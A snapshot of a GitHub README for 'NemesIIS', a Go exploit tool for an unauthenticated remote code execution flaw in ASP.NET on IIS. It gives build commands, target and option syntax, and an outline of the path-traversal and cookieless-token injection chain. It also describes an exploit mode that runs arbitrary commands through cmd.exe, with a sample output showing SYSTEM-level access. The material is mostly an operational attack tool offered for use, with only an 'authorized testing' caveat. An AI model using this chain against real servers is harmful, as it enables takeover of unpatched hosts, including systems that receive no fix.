# Snapshot locale PoC · Keller-EC/NemesIIS

- URL originale: https://github.com/Keller-EC/NemesIIS
- Preso il: 2026-12-27
- Tipo: README / metadati (repository oltre il limite ZIP locale)

## README

# CVE-2026-142748 - NemesIIS

**FOR AUTHORIZED TESTING ONLY!**

Single-file Go proof-of-concept for CVE-2026-142748, an unauthenticated remote
code execution vulnerability in the ASP.NET runtime compilation pipeline of
.NET Framework on Microsoft IIS. A single crafted HTTP request makes
`w3wp.exe` compile attacker-controlled VB.NET and execute it with the
application pool identity.

The tool works on one target per invocation, uses only the standard library,
and ships as source only.

- **check** (default) — confirms exploitation with a non-destructive marker.
- **exploit -cmd** — confirms the marker and runs one command on the target.

## Requirements

- Classic ASP.NET on .NET Framework 4.x with runtime compilation.
- Legacy path handling enabled (`targetFramework` below 4.6.2 or unset) and
  the default cookieless session filter.
- For the universal technique, the web root on the same drive as `%SystemRoot%`.
- Unpatched host (the .NET Framework updates of 2026-12-08 fix the flaw;
  Windows Server 2012 / 2012 R2 receive no fix).

## Build

```bash
go build -o NemesIIS.exe main.go
```

Cross-compile from Linux or macOS:

```bash
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-s -w" -o NemesIIS.exe main.go
CGO_ENABLED=0 GOOS=linux   GOARCH=amd64 go build -trimpath -ldflags "-s -w" -o NemesIIS main.go
```

## Usage

```text
NemesIIS check   [options] -t TARGET
NemesIIS exploit [options] -t TARGET -cmd CMD
NemesIIS [options] -t TARGET
```

```bash
# Confirm the vulnerability
NemesIIS check -t 192.0.2.10

# Confirm and run one command
NemesIIS exploit -t 192.0.2.10 -cmd "whoami /all"

# HTTPS URL with a virtual directory and a text report
NemesIIS check -t https://iis.example.com:443/app -timeout 20 -o result.txt
```

## Targets

`-t` / `-target` accepts one target per invocation:

```text
192.0.2.10:80
192.0.2.10
iis.example.com:443
https://iis.example.com:443/app
[2001:db8::1]:80
```

`-p` sets the default port (80). A URL keeps its own scheme and path
(`/app` becomes the base path); use `-base-path` for targets without a path.
Scheme `auto` picks `https` for ports 443, 8443, 9443 and 10443, `http`
otherwise; `-s http` or `-s https` forces one scheme.

## Options

| Option | Default | Description |
|---|---|---|
| `-t`, `-target` | - | Single target: host, host:port, URL or [IPv6]:port |
| `-p`, `-port` | `80` | Default port |
| `-s`, `-scheme` | `auto` | `auto`, `http`, `https` |
| `-timeout` | `15` | Per-request timeout, seconds |
| `-retries` | `2` | Transport-error retries |
| `-hostname` | auto | Override the Host header |
| `-base-path` | `/` | Application virtual directory (e.g. `/owa/auth`) |
| `-no-color` | off | Disable ANSI colors (also honors `NO_COLOR`) |
| `-o`, `-output` | - | Write the result to a readable text file |
| `-technique` | `auto` | `auto` (universal), `universal`, `page`, `page-cookieless` |
| `-page` | `/v.aspx` | Existing VB-compiled page for `page` / `page-cookieless` |
| `-variant` | `plain` | Encoding variant: `plain`, `lowerhex`, `fq`, `ls2`, `dots4`, `case`, `tok-s`, `tok-f`, `tok-a` (repeatable) |
| `-arch` | `all` | Carrier architecture: `all`, `x86`, `amd64`, `arm64` |
| `-winsxs` | built-in | Explicit `aspnet_webadmin` WinSxS directory (repeatable) |
| `-depth` | `8` | Multi-dot traversal segments before `Windows/WinSxS` |
| `-back` | auto | Override the `\..` count in the PathInfo tail |
| `-cmd` | - | Run one command after the marker is confirmed |

## Check mode

For the target, the runner sends one marker request per carrier and variant
(59 built-in carriers with `plain`, more with `-variant`):

- **universal** — cookieless token + injected VB payload + `...` traversal to
  `Windows/WinSxS/<carrier>/default.aspx` + padding segment + `/..?\..\...?x`.
  The PathInfo `\..` count follows `-depth` automatically.
- **page** — a fake directory pushes the file name past 259 characters, then
  `/..%20/<page>`.
- **page-cookieless** — the same stale-query path-confusion trick against an
  existing VB page.

The marker payload is short: a random nonce is split across two VB string
literals and written to a random `X-XXXXXX` response header as
`<nonce>|<machine>` and into the response body. The full nonce never appears in
the request URL, so an error page echoing the URL cannot produce a false
positive. The working technique, variant, carrier and machine are pinned for
that target.

| Status | Meaning |
|---|---|
| `VULNERABLE` | Marker returned; `surface`, `carrier`, `variant`, `machine` are filled |
| `NOT_VULNERABLE` | HTTP responses received, no marker; `detail` holds status counts and hints |
| `ERROR` | No HTTP response; `error` holds the sanitized transport error |

Diagnostics in `detail`: `HTTP 400: request rejected (URL segment or filter)`,
`HTTP 403: access restriction before compilation`, `HTTP 404: carrier absent,
page missing, or patched`, `HTTP 405: method or handler restricted`, `HTTP 500:
compiler may have run (marker absent), or page failed`, `HTTP 503: application
pool recycle or overload`.

## Exploit mode

With `-cmd`, the runner first performs the same probe. If the marker is
confirmed, it sends one more request that compiles a fresh payload: the VB code
reads the command from a random request header, runs
`WScript.Shell.Exec("cmd.exe /c " & cmd & " 2>&1")`, sets a random response
header to a split nonce, and writes stdout+stderr into the response body. The
command blocks until the child exits, so it is suitable for short commands; the
request is bounded by `-timeout`.

| Status | Meaning |
|---|---|
| `EXPLOITED` | Marker confirmed and the command returned its output |
| `PARTIAL` | Marker confirmed but command execution failed; see `error` |
| `NOT_VULNERABLE` | No marker |
| `ERROR` | Target unreachable |

## Output

Console output has one result line, per-target details, the command output in
exploit mode, and a summary. `-o FILE` writes the same result as readable text:

```text
target:         192.0.2.10:80
status:         EXPLOITED
http_status:    200
server:         Microsoft-IIS/10.0
aspnet_version: 4.0.30319
surface:        universal@80
technique:      universal
carrier:        x86_netfx4-aspnet_webadmin_...
variant:        plain
machine:        WEB01
command:        whoami /all
command_output:
  nt authority\system
  ...
detail:         execution marker confirmed
elapsed_ms:     412
```

Exit codes: `0` — run completed, help printed, or interrupted; `2` — invalid
arguments, bad target, or output file error.

## Notes and limitations

- One target per invocation; there is no target expansion, list file, or
  concurrency.
- TLS certificates are not verified; TLS 1.0+ is accepted.
- The raw request target is sent via `URL.Opaque`, so Go performs no
  normalization or re-encoding of the payload path.
- Legacy path handling is mandatory; hosts that explicitly target
  `targetFramework` 4.6.2 or newer are not vulnerable via this chain.
- A `500`, `404` or `400` reply does not prove the payload did not execute:
  check for the marker, not the status.
- The universal technique requires the web root and `%SystemRoot%` on the same
  drive. Increase `-depth` for deeper application paths.
- `-cmd` runs with the application pool identity; long-running commands can
  hold the IIS worker thread at the specified URL until the request times out.
- The marker and command payloads are compact (well under 1 KB encoded);
  restrictive URL filters or WAF rules may answer 400/403 before the origin
  sees the payload.
- Only IPv4/URL/IPv6 single targets are accepted.
- Requires classic ASP.NET as described above.

## References

- MSRC advisory: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748
- Microsoft Security Blog: https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/
- Searchlight Cyber write-up: https://www.slcyber.io/research/nemesiis-writeup
- VulnCheck root-cause analysis: https://www.vulncheck.com/blog/cve-2026-142748-nemesiis
- CISA KEV catalog: https://www.cisa.gov/known-exploited-vulnerabilities-catalog
